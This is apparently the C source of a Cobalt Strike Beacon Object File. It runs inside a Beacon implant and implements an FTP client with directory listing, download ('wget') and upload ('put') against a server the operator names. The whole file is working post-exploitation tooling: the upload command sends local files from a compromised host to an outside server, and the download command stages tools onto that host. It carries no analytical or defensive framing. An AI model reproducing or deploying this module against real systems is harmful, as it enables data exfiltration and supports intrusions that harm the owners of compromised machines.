#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wininet.h>
#include "beacon.h"

// WinINet APIs
DECLSPEC_IMPORT HINTERNET WINAPI WININET$InternetOpenW(LPCWSTR lpszAgent, DWORD dwAccessType, LPCWSTR lpszProxyName, LPCWSTR lpszProxyBypass, DWORD dwFlags);
DECLSPEC_IMPORT HINTERNET WINAPI WININET$InternetConnectW(HINTERNET hInternet, LPCWSTR lpszServerName, INTERNET_PORT nServerPort, LPCWSTR lpszUserName, LPCWSTR lpszPassword, DWORD dwService, DWORD dwFlags, DWORD_PTR dwContext);
DECLSPEC_IMPORT HINTERNET WINAPI WININET$FtpFindFirstFileW(HINTERNET hConnect, LPCWSTR lpszSearchFile, WIN32_FIND_DATAW *lpFindFileData, DWORD dwFlags, DWORD_PTR dwContext);
DECLSPEC_IMPORT BOOL WINAPI WININET$InternetFindNextFileW(HINTERNET hFind, LPVOID lpvFindData);
DECLSPEC_IMPORT BOOL WINAPI WININET$InternetCloseHandle(HINTERNET hInternet);
DECLSPEC_IMPORT BOOL WINAPI WININET$FtpSetCurrentDirectoryW(HINTERNET hConnect, LPCWSTR lpszDirectory);
DECLSPEC_IMPORT BOOL WINAPI WININET$FtpGetCurrentDirectoryW(HINTERNET hConnect, LPWSTR lpszCurrentDirectory, LPDWORD lpdwCurrentDirectory);
DECLSPEC_IMPORT BOOL WINAPI WININET$FtpGetFileW(HINTERNET hConnect, LPCWSTR lpszRemoteFile, LPCWSTR lpszNewFile, BOOL fFailIfExists, DWORD dwFlagsAndAttributes, DWORD dwFlags, DWORD_PTR dwContext);
DECLSPEC_IMPORT BOOL WINAPI WININET$FtpPutFileW(HINTERNET hConnect, LPCWSTR lpszLocalFile, LPCWSTR lpszNewRemoteFile, DWORD dwFlags, DWORD_PTR dwContext);

// Kernel32 API
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetLastError(void);

// MSVCRT APIs
DECLSPEC_IMPORT int __cdecl MSVCRT$strcmp(const char *str1, const char *str2);

// Converts ASCII to Wide string (WinINet needs Wide strings)
int ToWideChar(const char *src, wchar_t *dst, int dstSize) {
    int i = 0;
    while (src[i] != '\0' && i < dstSize - 1) {
        dst[i] = (wchar_t)src[i];
        i++;
    }
    dst[i] = L'\0';
    return i;
}

// Lists directory contents using format buffer (clean single output)
void FtpListDirectory(HINTERNET hSession) {
    WIN32_FIND_DATAW findData;
    HINTERNET hFind;
    int fileCount = 0;
    DWORD error;
    formatp out;
    char *output;
    int outputSize;
    
    BeaconFormatAlloc(&out, 4096);
    
    hFind = WININET$FtpFindFirstFileW(hSession, L"*", &findData, 0, 0);
    
    if (hFind == NULL) {
        error = KERNEL32$GetLastError();
        if (error == ERROR_NO_MORE_FILES) {
            BeaconFormatPrintf(&out, "Directory is empty\n");
        } else {
            BeaconFormatPrintf(&out, "FtpFindFirstFile failed. Error: %d\n", error);
        }
        output = BeaconFormatToString(&out, &outputSize);
        BeaconOutput(CALLBACK_OUTPUT, output, outputSize);
        BeaconFormatFree(&out);
        return;
    }
    
    do {
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            BeaconFormatPrintf(&out, "%-20ls  <DIR>\n", findData.cFileName);
        } else {
            BeaconFormatPrintf(&out, "%-20ls  %d bytes\n", findData.cFileName, findData.nFileSizeLow);
        }
        fileCount++;
    } while (WININET$InternetFindNextFileW(hFind, &findData));
    
    error = KERNEL32$GetLastError();
    if (error != ERROR_NO_MORE_FILES) {
        BeaconFormatPrintf(&out, "InternetFindNextFile stopped. Error: %d\n", error);
    }
    
    WININET$InternetCloseHandle(hFind);
    
    BeaconFormatPrintf(&out, "Total: %d items\n", fileCount);
    
    output = BeaconFormatToString(&out, &outputSize);
    BeaconOutput(CALLBACK_OUTPUT, output, outputSize);
    BeaconFormatFree(&out);
}

// Downloads a file from FTP server (wget command)
void FtpDownloadFile(HINTERNET hSession, char *remoteFile, char *localFile) {
    wchar_t remoteW[512];
    wchar_t localW[512];
    DWORD error;
    
    if (localFile == NULL || localFile[0] == '\0') {
        localFile = remoteFile;
    }
    
    ToWideChar(remoteFile, remoteW, 512);
    ToWideChar(localFile, localW, 512);
    
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Downloading: %s - %s", remoteFile, localFile);
    
    if (WININET$FtpGetFileW(hSession, remoteW, localW, FALSE, FILE_ATTRIBUTE_NORMAL, FTP_TRANSFER_TYPE_BINARY, 0)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Downloaded successfully: %s", localFile);
    } else {
        error = KERNEL32$GetLastError();
        BeaconPrintf(CALLBACK_ERROR, "[-] Download failed. Error: %d", error);
    }
}

// Uploads a file to FTP server (put command)
void FtpUploadFile(HINTERNET hSession, char *localFile, char *remoteFile) {
    wchar_t localW[512];
    wchar_t remoteW[512];
    DWORD error;
    
    if (remoteFile == NULL || remoteFile[0] == '\0') {
        remoteFile = localFile;
    }
    
    ToWideChar(localFile, localW, 512);
    ToWideChar(remoteFile, remoteW, 512);
    
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Uploading: %s - %s", localFile, remoteFile);
    
    if (WININET$FtpPutFileW(hSession, localW, remoteW, FTP_TRANSFER_TYPE_BINARY, 0)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Uploaded successfully: %s", remoteFile);
    } else {
        error = KERNEL32$GetLastError();
        BeaconPrintf(CALLBACK_ERROR, "[-] Upload failed. Error: %d", error);
    }
}

// Main entry point - called by Beacon
void go(char *args, int len) {
    datap parser;
    char *server = NULL;
    char *username = NULL;
    char *password = NULL;
    char *command = NULL;
    char *arg1 = NULL;
    char *arg2 = NULL;
    
    HINTERNET hInternet = NULL;
    HINTERNET hFtpSession = NULL;
    wchar_t serverW[256];
    wchar_t userW[256];
    wchar_t passW[256];
    wchar_t dirPathW[256];
    
    BeaconDataParse(&parser, args, len);
    
    // Parse required arguments
    server = BeaconDataExtract(&parser, NULL);
    if (!server || server[0] == '\0') {
        BeaconPrintf(CALLBACK_ERROR, "[-] FTP server required");
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Usage: ftp <server> <username> <password> <command> [arg1] [arg2]");
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Commands: dir, wget, put");
        return;
    }
    
    username = BeaconDataExtract(&parser, NULL);
    if (!username || username[0] == '\0') {
        BeaconPrintf(CALLBACK_ERROR, "[-] Username required");
        return;
    }
    
    password = BeaconDataExtract(&parser, NULL);
    if (!password || password[0] == '\0') {
        BeaconPrintf(CALLBACK_ERROR, "[-] Password required");
        return;
    }
    
    command = BeaconDataExtract(&parser, NULL);
    if (!command || command[0] == '\0') {
        BeaconPrintf(CALLBACK_ERROR, "[-] Command required (dir, wget, put)");
        return;
    }
    
    // Parse optional arguments
    if (BeaconDataLength(&parser) > 0) {
        arg1 = BeaconDataExtract(&parser, NULL);
    }
    
    if (BeaconDataLength(&parser) > 0) {
        arg2 = BeaconDataExtract(&parser, NULL);
    }
    
    // Convert to Wide strings
    ToWideChar(server, serverW, 256);
    ToWideChar(username, userW, 256);
    ToWideChar(password, passW, 256);
    
    // Initialize WinINet
    hInternet = WININET$InternetOpenW(L"FTP_Client", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[-] InternetOpen failed. Error: %d", KERNEL32$GetLastError());
        return;
    }
    
    // Connect to FTP server
    hFtpSession = WININET$InternetConnectW(
        hInternet,
        serverW,
        INTERNET_DEFAULT_FTP_PORT,
        userW,
        passW,
        INTERNET_SERVICE_FTP,
        INTERNET_FLAG_PASSIVE,
        0
    );
    
    if (hFtpSession == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[-] InternetConnect failed. Error: %d", KERNEL32$GetLastError());
        WININET$InternetCloseHandle(hInternet);
        return;
    }
    
    // Execute command
    if (MSVCRT$strcmp(command, "dir") == 0) {
        if (arg1 != NULL && arg1[0] != '\0') {
            ToWideChar(arg1, dirPathW, 256);
            if (!WININET$FtpSetCurrentDirectoryW(hFtpSession, dirPathW)) {
                BeaconPrintf(CALLBACK_ERROR, "[-] Failed to change directory: %s", arg1);
                WININET$InternetCloseHandle(hFtpSession);
                WININET$InternetCloseHandle(hInternet);
                return;
            }
        }
        FtpListDirectory(hFtpSession);
    }
    else if (MSVCRT$strcmp(command, "wget") == 0) {
        if (arg1 == NULL || arg1[0] == '\0') {
            BeaconPrintf(CALLBACK_ERROR, "[-] Filename required for wget");
            WININET$InternetCloseHandle(hFtpSession);
            WININET$InternetCloseHandle(hInternet);
            return;
        }
        FtpDownloadFile(hFtpSession, arg1, arg2);
    }
    else if (MSVCRT$strcmp(command, "put") == 0) {
        if (arg1 == NULL || arg1[0] == '\0') {
            BeaconPrintf(CALLBACK_ERROR, "[-] Filename required for put");
            WININET$InternetCloseHandle(hFtpSession);
            WININET$InternetCloseHandle(hInternet);
            return;
        }
        FtpUploadFile(hFtpSession, arg1, arg2);
    }
    else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Unknown command: %s", command);
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Supported commands: dir, wget, put");
    }
    
    // Clean up
    WININET$InternetCloseHandle(hFtpSession);
    WININET$InternetCloseHandle(hInternet);
}